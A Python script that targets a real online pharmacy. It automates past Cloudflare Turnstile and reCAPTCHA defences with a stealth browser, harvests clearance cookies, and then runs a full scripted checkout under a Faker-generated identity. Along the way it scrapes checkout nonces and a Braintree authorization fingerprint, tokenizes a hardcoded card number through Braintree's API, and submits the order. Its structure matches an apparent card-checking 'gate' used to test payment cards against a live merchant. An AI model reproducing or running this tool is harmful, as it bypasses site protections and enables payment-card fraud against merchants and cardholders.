# ============================================================
#  std imports
# ============================================================
import asyncio
import base64
import json
import re
import time
import uuid

from dataclasses import dataclass, field
from datetime import datetime
from typing import Optional
from urllib.parse import urlparse

# ============================================================
#  external imports
# ============================================================
import requests  # used only for external fallback via _tracked
import user_agent  # noqa: F401 (kept for compatibility)
from curl_cffi import requests as curl_requests, CurlMime  # noqa: F401
from faker import Faker
from camoufox.async_api import AsyncCamoufox


# ============================================================
#  session (single instance, shared across HTTP phase)
# ============================================================
r = curl_requests.Session(impersonate="firefox133")


# ============================================================
#  faker data
# ============================================================
fake = Faker("en_US")
f = fake.first_name()
l = fake.last_name()
t = fake.state_abbr()
k = f"{f} {l}"
e = f"{f.lower()}.{l.lower()}@gmail.com"
s = fake.street_address()
c = fake.city()
p = fake.postcode()
ph = fake.phone_number()
sess = str(uuid.uuid4())


# ============================================================
#  config
# ============================================================
ENABLE_RECAPTCHA_V3 = False
ENABLE_CF_TURNSTILE = True

TARGET_URL = "https://pureprescriptions.com/"
PROXY = None
HEADLESS = True
TIMEOUT = 60000
POLL_INTERVAL = 1.0

RECAPTCHA_RELOAD_PATTERNS = (
    "recaptcha/api2/reload",
    "recaptcha/enterprise/reload",
)

cookies: dict = {}
cf_turnstile_token: Optional[str] = None
recaptcha_v3_token: Optional[str] = None
browser_user_agent: Optional[str] = None
result: Optional["GateResult"] = None


# ============================================================
#  GateResult + CloudflareGate (unchanged)
# ============================================================
@dataclass
class GateResult:
    cleared: bool
    cookie: Optional[str] = None
    token: Optional[str] = None
    recaptcha_v3_token: Optional[str] = None
    user_agent: Optional[str] = None
    cookies: list = field(default_factory=list)
    challenge_type: str = "unknown"
    error: Optional[str] = None
    page_url: Optional[str] = None
    page_title: Optional[str] = None


class CloudflareGate:
    TURNSTILE_IFRAME = "iframe[src*='challenges.cloudflare.com']"
    CHALLENGE_MARKERS = (
        "Just a moment",
        "Checking your browser",
        "cf-browser-verification",
        "challenge-platform",
    )
    TURNSTILE_INPUT = "input[name='cf-turnstile-response']"
    TURNSTILE_TEXTAREA = "textarea[name='cf-turnstile-response']"

    def __init__(self, target_url: str, proxy: Optional[str] = None,
                 headless: bool = True, timeout: int = TIMEOUT,
                 poll_interval: float = POLL_INTERVAL):
        parsed = urlparse(target_url)
        if parsed.scheme not in ("http", "https") or not parsed.netloc:
            raise ValueError(f"invalid target url: {target_url}")
        self.url = target_url
        self.proxy = proxy
        self.headless = headless
        self.timeout = timeout
        self.poll_interval = poll_interval

    def _launch(self):
        options = {"headless": self.headless}
        if self.proxy:
            pp = urlparse(self.proxy)
            pc = {"server": f"{pp.scheme}://{pp.hostname}:{pp.port}"}
            if pp.username and pp.password:
                pc["username"] = pp.username
                pc["password"] = pp.password
            options["proxy"] = pc
        return AsyncCamoufox(**options)

    async def _detect_challenge(self, page) -> tuple[str, Optional[str]]:
        try:
            html = await page.content()
        except Exception as exc:
            return "error", str(exc)
        if "cf-turnstile-response" in html or "cf-turnstile" in html:
            return "turnstile", None
        for marker in self.CHALLENGE_MARKERS:
            if marker.lower() in html.lower():
                return "challenge", None
        return "clear", None

    async def _wait_turnstile_token(self, page):
        loop = asyncio.get_running_loop()
        deadline = loop.time() + self.timeout / 1000
        last_cookies, cookie_error = [], None
        while loop.time() < deadline:
            if page.is_closed():
                return None, last_cookies, "Page closed during wait"
            try:
                last_cookies = await page.context.cookies()
            except Exception as exc:
                cookie_error = f"Failed to read cookies: {exc}"
            try:
                token = await page.evaluate(
                    f"""
                    (() => {{
                        const el = document.querySelector("{self.TURNSTILE_INPUT}")
                                 || document.querySelector("{self.TURNSTILE_TEXTAREA}");
                        return el ? el.value : null;
                    }})()
                    """
                )
                if token and len(token) > 20:
                    return token, last_cookies, cookie_error
            except Exception:
                pass
            try:
                iframe_el = page.frame_locator(self.TURNSTILE_IFRAME)
                cb = iframe_el.locator("input[type='checkbox']")
                if await cb.count() > 0:
                    await cb.first.click(force=True, timeout=2000)
                else:
                    iframe = page.locator(self.TURNSTILE_IFRAME).first
                    if await iframe.is_visible():
                        await iframe.click(force=True, timeout=2000)
            except Exception:
                pass
            await asyncio.sleep(self.poll_interval)
        return None, last_cookies, "turnstile token timeout"

    async def _wait_clearance(self, page):
        loop = asyncio.get_running_loop()
        deadline = loop.time() + self.timeout / 1000
        last_cookies, cookie_error = [], None
        while loop.time() < deadline:
            if page.is_closed():
                return None, last_cookies, "Page closed during wait"
            try:
                last_cookies = await page.context.cookies()
            except Exception as exc:
                cookie_error = f"Failed to read cookies: {exc}"
            for ck in last_cookies:
                if ck.get("name") == "cf_clearance" and ck.get("value"):
                    return ck["value"], last_cookies, cookie_error
            await asyncio.sleep(self.poll_interval)
        return None, last_cookies, "cf_clearance timeout"

    async def solve(self) -> GateResult:
        kind, cleared = "unknown", False
        token = cookie = None
        final_cookies = []
        error_msg = None
        page_url = page_title = None
        browser_ua = None
        recaptcha_holder = {"token": None}
        on_response = None

        try:
            async with self._launch() as browser:
                page = await browser.new_page()

                if ENABLE_RECAPTCHA_V3:
                    async def on_response(response):
                        try:
                            if any(p in response.url for p in RECAPTCHA_RELOAD_PATTERNS):
                                raw = await response.body()
                                text = raw.decode("utf-8", errors="ignore")
                                m = re.search(r'rresp","(.+?)"', text)
                                if m:
                                    recaptcha_holder["token"] = m.group(1)
                        except Exception:
                            pass
                    page.on("response", on_response)

                try:
                    await page.goto(self.url, timeout=self.timeout)
                    try:
                        browser_ua = await page.evaluate("navigator.userAgent")
                    except Exception:
                        pass
                    await asyncio.sleep(2)

                    if ENABLE_CF_TURNSTILE:
                        kind, detect_err = await self._detect_challenge(page)
                        if kind == "error":
                            error_msg = f"Detection failed: {detect_err}"
                        elif kind == "turnstile":
                            token, final_cookies, wait_err = await self._wait_turnstile_token(page)
                            if token:
                                cleared = True
                                if wait_err:
                                    error_msg = wait_err
                            else:
                                error_msg = wait_err
                        elif kind == "challenge":
                            cookie, final_cookies, wait_err = await self._wait_clearance(page)
                            if cookie:
                                cleared = True
                                if wait_err:
                                    error_msg = wait_err
                            else:
                                error_msg = wait_err
                        else:
                            try:
                                final_cookies = await page.context.cookies()
                                cleared = True
                            except Exception as exc:
                                error_msg = f"Failed to read cookies: {exc}"
                    else:
                        try:
                            final_cookies = await page.context.cookies()
                            cleared = True
                        except Exception as exc:
                            error_msg = f"Failed to read cookies: {exc}"

                    if ENABLE_RECAPTCHA_V3 and not recaptcha_holder["token"]:
                        loop = asyncio.get_running_loop()
                        sd = loop.time() + min(5.0, self.timeout / 1000)
                        while loop.time() < sd and not recaptcha_holder["token"]:
                            await asyncio.sleep(self.poll_interval)

                except Exception as exc:
                    error_msg = str(exc) if not error_msg else f"{error_msg}; {exc}"
                finally:
                    if on_response is not None:
                        try:
                            page.remove_listener("response", on_response)
                        except Exception:
                            pass
                    if not page.is_closed():
                        try:
                            latest = await page.context.cookies()
                            if latest:
                                final_cookies = latest
                        except Exception as exc:
                            if not error_msg:
                                error_msg = f"Failed final cookie read: {exc}"
                        page_url = page.url
                        try:
                            page_title = await page.title()
                        except Exception:
                            pass
                    elif not error_msg:
                        error_msg = "Page or browser closed unexpectedly before completion"
        except Exception as exc:
            if not error_msg:
                error_msg = str(exc)

        return GateResult(
            cleared=cleared,
            cookie=cookie,
            token=token if ENABLE_CF_TURNSTILE else None,
            recaptcha_v3_token=recaptcha_holder["token"] if ENABLE_RECAPTCHA_V3 else None,
            user_agent=browser_ua,
            cookies=final_cookies,
            challenge_type=kind,
            error=error_msg,
            page_url=page_url,
            page_title=page_title,
        )


async def run_once(url: str = TARGET_URL, proxy: Optional[str] = PROXY,
                   headless: bool = HEADLESS) -> GateResult:
    """Unchanged behavior: launch browser once, extract cookies."""
    global cookies, cf_turnstile_token, recaptcha_v3_token, browser_user_agent
    gate = CloudflareGate(target_url=url, proxy=proxy, headless=headless)
    res = await gate.solve()
    cookies = {ck["name"]: ck["value"] for ck in res.cookies if ck.get("name")}
    cf_turnstile_token = res.token
    recaptcha_v3_token = res.recaptcha_v3_token
    browser_user_agent = res.user_agent
    return res


# ============================================================
#  COOKIE TRACKER (fixed: robust snapshot + Set-Cookie visibility)
# ============================================================
_prev_cookies_snapshot: dict = {}
_request_counter = 0


def _snapshot_cookies(session) -> dict:
    """Read session cookies without mutating state.

    Strategy:
      1) Try session.cookies.get_dict() (curl_cffi returns flat {name: value}).
      2) Fallback: iterate session.cookies.jar directly (http.cookiejar.CookieJar).
      3) Fallback: iterate session.cookies directly (mapping or jar).
    Never raises.
    """
    if session is None:
        return {}
    out: dict = {}

    cj = getattr(session, "cookies", None)
    if cj is None:
        return out

    # (1) get_dict
    try:
        gd = getattr(cj, "get_dict", None)
        if callable(gd):
            d = gd()
            if isinstance(d, dict):
                for kk, vv in d.items():
                    if isinstance(vv, str):
                        out[kk] = vv
                    elif isinstance(vv, dict):
                        # {domain: {path: {name: value}}} or {path: {name: value}}
                        for name, val in vv.items():
                            if isinstance(val, str):
                                out[name] = val
                            elif isinstance(val, dict):
                                inner = val.get("value")
                                if isinstance(inner, str):
                                    out[val.get("name", name)] = inner
                if out:
                    return out
    except Exception:
        pass

    # (2) jar iteration (http.cookiejar.CookieJar — yields Cookie objects)
    jar = getattr(cj, "jar", None)
    if jar is not None:
        try:
            for ck in jar:
                name = getattr(ck, "name", None)
                if not name and isinstance(ck, dict):
                    name = ck.get("name")
                value = getattr(ck, "value", None)
                if value is None and isinstance(ck, dict):
                    value = ck.get("value")
                if name:
                    out[name] = value if value is not None else ""
        except Exception:
            pass
        if out:
            return out

    # (3) iterate cookies object itself
    try:
        for ck in cj:
            name = getattr(ck, "name", None)
            if not name and isinstance(ck, dict):
                name = ck.get("name")
            value = getattr(ck, "value", None)
            if value is None and isinstance(ck, dict):
                value = ck.get("value")
            if name:
                out[name] = value if value is not None else ""
    except Exception:
        pass

    return out


def _diff_cookies(before: dict, after: dict):
    added = sorted(n for n in after if n not in before)
    removed = sorted(n for n in before if n not in after)
    updated = sorted(n for n in after if n in before and after[n] != before[n])
    return added, updated, removed


def _server_set_cookies(response) -> list[str]:
    """Return names of cookies the server sent via Set-Cookie for this response."""
    if response is None:
        return []
    names: list[str] = []

    rc = getattr(response, "cookies", None)
    if rc is not None:
        try:
            for ck in rc:
                n = getattr(ck, "name", None)
                if n:
                    names.append(n)
        except Exception:
            pass

    if not names:
        try:
            hdrs = response.headers
            if hasattr(hdrs, "get_list"):
                for raw in (hdrs.get_list("set-cookie") or []):
                    m = re.match(r"\s*([^=;]+)=", raw)
                    if m:
                        names.append(m.group(1).strip())
            else:
                if "set-cookie" in (k.lower() for k in hdrs.keys()):
                    val = hdrs.get("set-cookie") or hdrs.get("Set-Cookie") or ""
                    m = re.match(r"\s*([^=;]+)=", val)
                    if m:
                        names.append(m.group(1).strip())
        except Exception:
            pass

    return names


def _check_app_error(response, content_type: str) -> Optional[str]:
    """Detect application-level errors in HTTP-200 JSON responses."""
    if response is None:
        return None
    ct = (content_type or "").lower()
    if "json" not in ct and "text/json" not in ct:
        return None
    try:
        j = response.json()
    except Exception:
        return None
    if not isinstance(j, dict):
        return None
    if "error" in j and j.get("error"):
        return str(j["error"])[:200]
    if "success" in j and j.get("success") is False:
        return "success=false"
    if j.get("result") == "failure":
        msgs = j.get("messages")
        if isinstance(msgs, str) and msgs:
            return msgs[:200]
        return "result=failure"
    return None


def _track_request(session, method, url, response, start_time, error=None):
    global _request_counter, _prev_cookies_snapshot
    _request_counter += 1
    elapsed = time.time() - start_time
    is_external = session is None

    before = {} if is_external else _prev_cookies_snapshot
    after = {} if is_external else _snapshot_cookies(session)

    added, updated, removed = _diff_cookies(before, after)

    status = getattr(response, "status_code", None) if response is not None else None
    reason = getattr(response, "reason", "") if response is not None else ""
    status_str = f"{status} {reason}".strip() if status else "N/A"

    final_url = None
    redirects = 0
    content_type = ""
    if response is not None:
        try:
            final_url = str(response.url)
        except Exception:
            pass
        try:
            redirects = len(getattr(response, "history", []) or [])
        except Exception:
            pass
        try:
            content_type = response.headers.get("content-type", "") or ""
        except Exception:
            pass

    http_ok = response is not None and status is not None and 200 <= status < 400

    set_cookie_names = _server_set_cookies(response)
    set_cookie_received = bool(set_cookie_names)
    app_error = _check_app_error(response, content_type) if http_ok else None

    print(f"\n========== REQUEST #{_request_counter} ==========")
    print(f"Method: {method}")
    print(f"URL: {url}")
    if is_external:
        print("Session: EXTERNAL (not r)")
    print(f"Status: {status_str}")
    if content_type:
        print(f"Content-Type: {content_type}")
    if final_url and final_url != url:
        print(f"Final URL: {final_url}")
    print(f"Redirects: {redirects}")
    print(f"Time: {elapsed:.2f}s")
    print(f"HTTP Result: {'SUCCESS' if http_ok else 'FAILED'}")
    if error:
        print(f"Error: {error}")

    print("========== COOKIE TRACKING ==========")
    if is_external:
        print("Cookie tracking: N/A (external request)")
    else:
        print(f"Session Before: {len(before)}")
        print(f"Session After: {len(after)}")
        print()
        print(f"Set-Cookie Received: {'YES' if set_cookie_received else 'NO'}")
        if set_cookie_names:
            print(f"Server Set Cookies: {', '.join(sorted(set(set_cookie_names)))}")
        print()
        print(f"Added: {len(added)}" + (f" ({', '.join(added)})" if added else ""))
        print(f"Updated: {len(updated)}" + (f" ({', '.join(updated)})" if updated else ""))
        print(f"Removed: {len(removed)}" + (f" ({', '.join(removed)})" if removed else ""))
        print()
        print(f"cf_clearance in session: {'YES' if 'cf_clearance' in after else 'NO'}")

    print("========== DIAGNOSIS ==========")
    if not is_external:
        if set_cookie_received and not (added or updated or removed):
            print("Server sent Set-Cookie but session state unchanged.")
            print("Reason: parser may have missed updates, or values identical.")
        elif not set_cookie_received and not (added or updated or removed):
            print("No Set-Cookie header; no cookie changes.")
            print("Reason: NORMAL — server did not issue cookies on this response.")
        elif added or updated or removed:
            print("Cookie changes detected.")
            print(f"Reason: +{len(added)} new, ~{len(updated)} updated, -{len(removed)} removed")
    else:
        print("Cookie diagnosis: N/A")

    print(f"HTTP: {'SUCCESS' if http_ok else 'FAILED'}")
    if app_error:
        print(f"Operation: ERROR ({app_error})")
    else:
        print("Operation: NOT VERIFIED")
    print("=" * 40)

    if not is_external:
        _prev_cookies_snapshot = after


def _tracked(session, method, url, **kwargs):
    start = time.time()
    try:
        if session is None:
            response = getattr(requests, method.lower())(url, **kwargs)
        else:
            response = getattr(session, method.lower())(url, **kwargs)
    except Exception as exc:
        _track_request(session, method, url, None, start, error=str(exc))
        raise
    _track_request(session, method, url, response, start, error=None)
    return response


# ============================================================
#  STOP HELPER for checkout failure
# ============================================================
def _diagnose_checkout_failure(response):
    if response is None:
        print("[CHECKOUT] No response object")
        return
    print("\n----- CHECKOUT DIAGNOSIS -----")
    print(f"Status        : {response.status_code}")
    try:
        print(f"Content-Type  : {response.headers.get('content-type', '')}")
        print(f"Server        : {response.headers.get('server', '')}")
        cf_mit = response.headers.get("cf-mitigated", "")
        if cf_mit:
            print(f"CF-Mitigated  : {cf_mit}")
    except Exception:
        pass
    try:
        body = response.text or ""
        low = body.lower()
        if "just a moment" in low or "cf-challenge" in low or "challenge-platform" in low:
            print("Body hint     : Cloudflare challenge marker present")
        elif "forbidden" in low:
            print("Body hint     : generic 'Forbidden' text present")
        else:
            print(f"Body preview  : {body[:120]!r}")
    except Exception:
        pass
    print("------------------------------\n")


# ============================================================
#  MAIN — single entry point with cleanup
# ============================================================
async def main():
    global cookies, cf_turnstile_token, recaptcha_v3_token, browser_user_agent
    global result, _prev_cookies_snapshot

    # ---- Phase 1: browser / cookie extraction ----
    phase1_start = time.time()
    result = await run_once()
    phase1_elapsed = time.time() - phase1_start

    print("=" * 40)
    print("BROWSER PHASE SUMMARY")
    print("=" * 40)
    print("Cleared:", result.cleared)
    print("Challenge type:", result.challenge_type)
    print("Cookie count:", len(cookies))
    print("cf_clearance present:",
          any(ck.get("name") == "cf_clearance" and bool(ck.get("value"))
              for ck in result.cookies))
    print("Turnstile token present:", bool(cf_turnstile_token))
    print("reCAPTCHA v3 token present:", bool(recaptcha_v3_token))
    if result.error:
        print("Extraction error:", result.error)
    print(f"Browser phase time: {phase1_elapsed:.2f}s\n")

    # ---- Phase 2: seed HTTP session once ----
    if cookies:
        loaded = 0
        for name, value in cookies.items():
            if not name or value is None:
                continue
            try:
                r.cookies.set(name, str(value),
                              domain="pureprescriptions.com", path="/")
                loaded += 1
            except Exception:
                pass
        _prev_cookies_snapshot = _snapshot_cookies(r)
        print(f"[SESSION] Seeded {loaded}/{len(cookies)} cookie(s) into HTTP session.")
        print("[SESSION] Subsequent requests use them automatically; Set-Cookie updates handled by the session.")
    else:
        _prev_cookies_snapshot = _snapshot_cookies(r)
        print("[SESSION] WARNING: cookies is empty — browser extraction returned nothing.")
        if result is not None and result.error:
            print("[SESSION] Reason:", result.error)

    try:
        # ---- HTTP request 1: category page ----
        headers = {
            'authority': 'pureprescriptions.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'referer': 'https://pureprescriptions.com/',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
        }
        if browser_user_agent:
            headers['user-agent'] = browser_user_agent

        resp1 = _tracked(
            r, "GET",
            'https://pureprescriptions.com/product-category/womens-health/',
            headers=headers,
        )
        if resp1.status_code >= 400:
            print(f"[STOP] Category page failed (HTTP {resp1.status_code}).")
            return

        # ---- HTTP request 2: add_to_cart ----
        headers = {
            'authority': 'pureprescriptions.com',
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://pureprescriptions.com',
            'referer': 'https://pureprescriptions.com/product-category/womens-health/',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'x-requested-with': 'XMLHttpRequest',
        }
        if browser_user_agent:
            headers['user-agent'] = browser_user_agent

        resp2 = _tracked(
            r, "POST",
            'https://pureprescriptions.com/',
            params={'wc-ajax': 'add_to_cart'},
            headers=headers,
            data={'product_id': '719306', 'quantity': '1'},
        )
        # Explicit add_to_cart structural validation (200 is not proof)
        add_to_cart_ok = False
        try:
            aj = resp2.json()
            if isinstance(aj, dict):
                if "error" in aj and aj.get("error"):
                    print(f"[ADD_TO_CART] Application error: {str(aj['error'])[:200]}")
                elif "cart_hash" in aj or "fragments" in aj:
                    add_to_cart_ok = True
                    print("[ADD_TO_CART] Cart confirmed by server (cart_hash/fragments present).")
                else:
                    print("[ADD_TO_CART] Response OK but cart confirmation not found.")
        except Exception:
            print("[ADD_TO_CART] Response is not JSON — cannot verify cart.")
        if not add_to_cart_ok:
            print("[WARN] Cart confirmation NOT verified; proceeding cautiously.")

        # ---- HTTP request 3: checkout page (guarded) ----
        headers = {
            'authority': 'pureprescriptions.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'referer': 'https://pureprescriptions.com/product-category/womens-health/',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
        }
        if browser_user_agent:
            headers['user-agent'] = browser_user_agent

        resp3 = _tracked(
            r, "GET",
            'https://pureprescriptions.com/checkout/',
            headers=headers,
        )

        if not (200 <= resp3.status_code < 400):
            _diagnose_checkout_failure(resp3)
            print(f"[STOP] /checkout/ returned HTTP {resp3.status_code}. "
                  "Aborting dependent operations (nonce extraction, payment).")
            return

        # ---- Extract checkout tokens (safe) ----
        au = None
        m = re.search(r'_braintree_client_token\s*[=:]\s*\[\s*"([^"]+)"',
                      resp3.text, re.S)
        if m:
            s_tok = m.group(1).strip()
            s_tok += "=" * (-len(s_tok) % 4)
            try:
                token_data = json.loads(
                    base64.urlsafe_b64decode(s_tok).decode("utf-8")
                )
                au = token_data.get("authorizationFingerprint")
                print("authorizationFingerprint:", au)
            except Exception as exc:
                print(f"[WARN] Failed to decode braintree client token: {exc}")
        else:
            print("[WARN] braintree client token not found")

        m = re.search(r'name="woocommerce-process-checkout-nonce"[^>]*value="([^"]+)"',
                      resp3.text)
        non = m.group(1) if m else None
        print('woocommerce-process-checkout-nonce:', non)

        m = re.search(r'name="_wwp_nonce"[^>]*value="([^"]+)"', resp3.text)
        wwp = m.group(1) if m else None
        print('_wwp_nonce:', wwp)

        if not au or not non:
            print("[STOP] Missing required checkout tokens (au/nonce). "
                  "Aborting before Braintree call.")
            return

        # ---- Braintree tokenization ----
        headers = {
            'authority': 'payments.braintree-api.com',
            'accept': '*/*',
            'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'authorization': f'Bearer {au}',
            'braintree-version': '2018-05-10',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'referer': 'https://assets.braintreegateway.com/',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'cross-site',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 '
                          '(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        }
        json_data = {
            'clientSdkMetadata': {'source': 'client', 'integration': 'custom', 'sessionId': sess},
            'query': (
                'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) '
                '{ tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 '
                'cardholderName expirationMonth expirationYear binData { prepaid healthcare debit '
                'durbinRegulated commercial payroll issuingBank countryOfIssuance productId business '
                'consumer purchase corporate } } } }'
            ),
            'variables': {
                'input': {
                    'creditCard': {
                        'number': '4242424242424242',
                        'expirationMonth': '12',
                        'expirationYear': '2034',
                        'cvv': '123',
                        'billingAddress': {'postalCode': p, 'streetAddress': s},
                    },
                    'options': {'validate': False},
                },
            },
            'operationName': 'TokenizeCreditCard',
        }

        resp4 = _tracked(
            None, "POST",
            'https://payments.braintree-api.com/graphql',
            headers=headers, json=json_data,
        )

        # Safe extraction (no TypeError on None)
        tok = None
        try:
            j = resp4.json()
            if isinstance(j, dict):
                d = j.get("data")
                if isinstance(d, dict):
                    tcc = d.get("tokenizeCreditCard")
                    if isinstance(tcc, dict):
                        tok = tcc.get("token")
        except Exception as exc:
            print(f"[WARN] Could not parse Braintree response: {exc}")

        if not tok:
            print("[STOP] Braintree tokenization failed. Aborting before checkout submission.")
            return
        print("tokenizeCreditCard:", tok)

        client = str(uuid.uuid4())

        # ---- Checkout submission ----
        headers = {
            'authority': 'pureprescriptions.com',
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://pureprescriptions.com',
            'referer': 'https://pureprescriptions.com/checkout/',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'x-requested-with': 'XMLHttpRequest',
        }
        if browser_user_agent:
            headers['user-agent'] = browser_user_agent

        # Drop None-valued entries from the field list to avoid sending "None"
        raw_data = [
            ('wc_order_attribution_source_type', 'typein'),
            ('wc_order_attribution_referrer', '(none)'),
            ('wc_order_attribution_utm_campaign', '(none)'),
            ('wc_order_attribution_utm_source', '(direct)'),
            ('wc_order_attribution_utm_medium', '(none)'),
            ('wc_order_attribution_utm_content', '(none)'),
            ('wc_order_attribution_utm_id', '(none)'),
            ('wc_order_attribution_utm_term', '(none)'),
            ('wc_order_attribution_utm_source_platform', '(none)'),
            ('wc_order_attribution_utm_creative_format', '(none)'),
            ('wc_order_attribution_utm_marketing_tactic', '(none)'),
            ('wc_order_attribution_session_entry', 'https://pureprescriptions.com/'),
            ('wc_order_attribution_session_start_time',
             datetime.now().strftime("%Y-%m-%d %H:%M:%S")),
            ('wc_order_attribution_session_pages', '4'),
            ('wc_order_attribution_session_count', '1'),
            ('wc_order_attribution_user_agent',
             browser_user_agent or 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'),
            ('checkout_qty_941247095a326f806ffd24f912e6e382', '1'),
            ('autoship_frequency|941247095a326f806ffd24f912e6e382', '15'),
            ('account_password', 'Williams#123CR7o'),
            ('billing_email', e),
            ('billing_first_name', f),
            ('billing_last_name', l),
            ('ship_to_different_address', '1'),
            ('shipping_first_name', f),
            ('shipping_last_name', l),
            ('shipping_company', k),
            ('shipping_country', 'US'),
            ('shipping_address_1', s),
            ('shipping_address_2', ''),
            ('shipping_city', c),
            ('shipping_state', t),
            ('shipping_postcode', p),
            ('shipping_phone', ph),
            ('order_comments', ''),
            ('_wwp_nonce', wwp),
            ('_wp_http_referer', '/checkout/'),
            ('billing_company', k),
            ('billing_country', 'US'),
            ('billing_address_1', s),
            ('billing_address_2', ''),
            ('billing_city', c),
            ('billing_state', t),
            ('billing_postcode', p),
            ('billing_phone', ph),
            ('payment_method', 'braintree_cc'),
            ('braintree_cc_nonce_key', tok),
            ('braintree_cc_device_data', f'{{"correlation_id":"{client}"}}'),
            ('braintree_cc_3ds_nonce_key', ''),
            ('braintree_paypal_nonce_key', ''),
            ('braintree_paypal_device_data', f'{{"correlation_id":"{client}"}}'),
            ('braintree_applepay_nonce_key', ''),
            ('braintree_applepay_device_data', f'{{"correlation_id":"{client}"}}'),
            ('woocommerce-process-checkout-nonce', non),
            ('_wp_http_referer', '/?wc-ajax=update_order_review'),
            ('shipping_method[0]', 'flat_rate:10'),
            ('wc-points-rewards-max-points', '0'),
            ('pp2026_billing_same_as_shipping', '1'),
        ]
        data = [(k2, v2) for (k2, v2) in raw_data if v2 is not None]

        resp5 = _tracked(
            r, "POST",
            'https://pureprescriptions.com/',
            params={'wc-ajax': 'checkout'},
            headers=headers, data=data,
        )
        if resp5.status_code >= 400:
            print(f"[STOP] Checkout submission failed (HTTP {resp5.status_code}).")
            return

        # ---- Payment methods page ----
        headers = {
            'authority': 'pureprescriptions.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'referer': 'https://pureprescriptions.com/my-account/payment-methods/',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
        }
        if browser_user_agent:
            headers['user-agent'] = browser_user_agent

        _tracked(
            r, "GET",
            'https://pureprescriptions.com/my-account/add-payment-method/',
            headers=headers,
        )

    finally:
        # ---- cleanup ----
        try:
            r.close()
            print("\n[SESSION] HTTP session closed.")
        except Exception as exc:
            print(f"\n[SESSION] Failed to close HTTP session: {exc}")


if __name__ == "__main__":
    asyncio.run(main())
